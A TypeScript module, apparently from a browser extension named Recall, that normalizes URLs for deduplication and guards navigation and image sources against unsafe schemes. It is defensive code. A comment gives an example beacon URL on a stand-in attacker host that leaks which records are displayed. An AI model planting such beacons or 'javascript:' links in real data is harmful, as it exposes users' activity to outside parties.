// Canonical form of a URL, used as the deduplication key.
//
// Two links that open the same page should collapse to one saved resource even
// when they differ by campaign parameters, a fragment, or a trailing slash. The
// original URL is always kept alongside this on the resource, and it is the one
// we open — normalization is for matching only.
//
// This module also owns the guards that decide which URL strings may reach a
// sink: `safeHttpUrl` for anything we navigate to, `safeImageDataUrl` for
// anything we hand to an <img>. They live together because they answer the same
// question about the same kind of value, and because a sink that forgets to ask
// is the whole of findings H3 and M1.

// A block-list, which is the wrong shape for a security boundary but the right
// shape here: the default has to be "keep the parameter", because dropping one
// that mattered merges two different pages into one record.
//
// So this list holds only parameters that identify a *visitor*, never a
// resource. `ref`, `source` and `si` used to be here and are not any more: all
// three are load-bearing on real sites (`?source=` selects content on plenty of
// them), and widening the key is not free — see the note on scheme below.
const TRACKING_PARAMETERS = [
  /^utm_/,
  /^ga_/,
  /^mc_/,
  /^pk_/,
  /^hsa_/,
  /^_hs/,
  /^(fbclid|gclid|dclid|gbraid|wbraid|msclkid|yclid|twclid|igshid|mkt_tok|ref_src)$/,
];

const isTracking = (key: string) => {
  const lower = key.toLowerCase();
  return TRACKING_PARAMETERS.some((pattern) => pattern.test(lower));
};

/**
 * Returns the canonical form of `raw`, or "" when it is not a URL we can key on
 * (empty, malformed, or a non-web scheme such as chrome:// or about:blank).
 */
export function normalizeUrl(raw: string | undefined | null): string {
  if (!raw) return "";

  let url: URL;
  try {
    url = new URL(raw);
  } catch {
    return "";
  }

  if (url.protocol !== "http:" && url.protocol !== "https:") return "";

  url.hash = "";
  url.username = "";
  url.password = "";
  url.hostname = url.hostname.toLowerCase().replace(/^www\./, "");

  if ((url.protocol === "http:" && url.port === "80") || (url.protocol === "https:" && url.port === "443")) {
    url.port = "";
  }

  const kept = [...url.searchParams.entries()]
    .filter(([key]) => !isTracking(key))
    .sort(([a], [b]) => (a < b ? -1 : a > b ? 1 : 0));
  url.search = "";
  for (const [key, value] of kept) url.searchParams.append(key, value);

  // A trailing slash on a path is not meaningful; on the bare origin it is.
  if (url.pathname.length > 1 && url.pathname.endsWith("/")) {
    url.pathname = url.pathname.replace(/\/+$/, "");
  }

  // The scheme is part of the key.
  //
  // It used to be dropped, so that http:// and https:// of the same page would
  // match. That is a convenience with a cost nobody priced: this key decides
  // which saved record a capture lands *on top of*. Two pages that share a key
  // are one record, and the one that saves second overwrites the first's URL
  // and appends to its notes. Under http:// the page a user is looking at is
  // whatever the network handed them, so merging it onto their https:// entry
  // lets an attacker on the path edit a record they never touched.
  //
  // The cost of keeping the scheme is a second entry for a site that serves
  // both and does not redirect — rare, and visible. The cost of dropping it is
  // a silent merge, which is neither.
  return `${url.protocol}//${url.hostname}${url.port ? `:${url.port}` : ""}${url.pathname}${url.search}`;
}

/**
 * The URL if it is one we are willing to navigate to, otherwise undefined.
 *
 * `normalizeUrl` above also rejects non-web schemes, but its result is the
 * *matching* key — it is not the string anything opens. This is the guard for
 * the opening side, and it has to be applied separately: a resource carries its
 * original URL precisely so that it, rather than the canonical form, is what we
 * navigate to. A record can arrive from a restored backup, where every field is
 * whatever the file said, so "javascript:", "data:", "file:" and application
 * schemes all have to be turned away before anything hands the string to
 * window.open.
 */
export function safeHttpUrl(raw: string | undefined | null): string | undefined {
  if (!raw) return undefined;

  let url: URL;
  try {
    url = new URL(raw);
  } catch {
    return undefined;
  }

  return url.protocol === "http:" || url.protocol === "https:" ? url.href : undefined;
}

/**
 * A screenshot is only ever a base64 image we produced ourselves. Anything else
 * is dropped.
 *
 * `screenshot` is documented as a base64 PNG but it is typed as a plain string
 * and it goes straight into `<img src>`. An extension page's default CSP
 * constrains scripts, not images, so a record carrying
 * "https://evil.example/beacon.png?id=…" makes the library issue that request
 * on render — from the extension's own context, one URL per record, revealing
 * which entries are on screen and when. SECURITY.md promises Recall makes no
 * network requests at all, so this is not a weakness in a defence, it is the
 * only crack in the product's central claim.
 *
 * Hence an allow-list rather than a block-list: the shape our own
 * `cropDataUrl` emits, and nothing else. Remote schemes, blob: and SVG (which
 * can carry script) all fail it without being enumerated.
 */
const IMAGE_DATA_URL = /^data:image\/(?:png|jpeg|webp);base64,[A-Za-z0-9+/]+={0,2}$/;

export function safeImageDataUrl(raw: string | undefined | null): string | undefined {
  if (!raw) return undefined;
  return IMAGE_DATA_URL.test(raw) ? raw : undefined;
}

/** Host of a URL without the scheme or "www.", for display and grouping. */
export function domainOf(raw: string | undefined | null): string {
  if (!raw) return "";
  try {
    return new URL(raw).hostname.toLowerCase().replace(/^www\./, "");
  } catch {
    return "";
  }
}
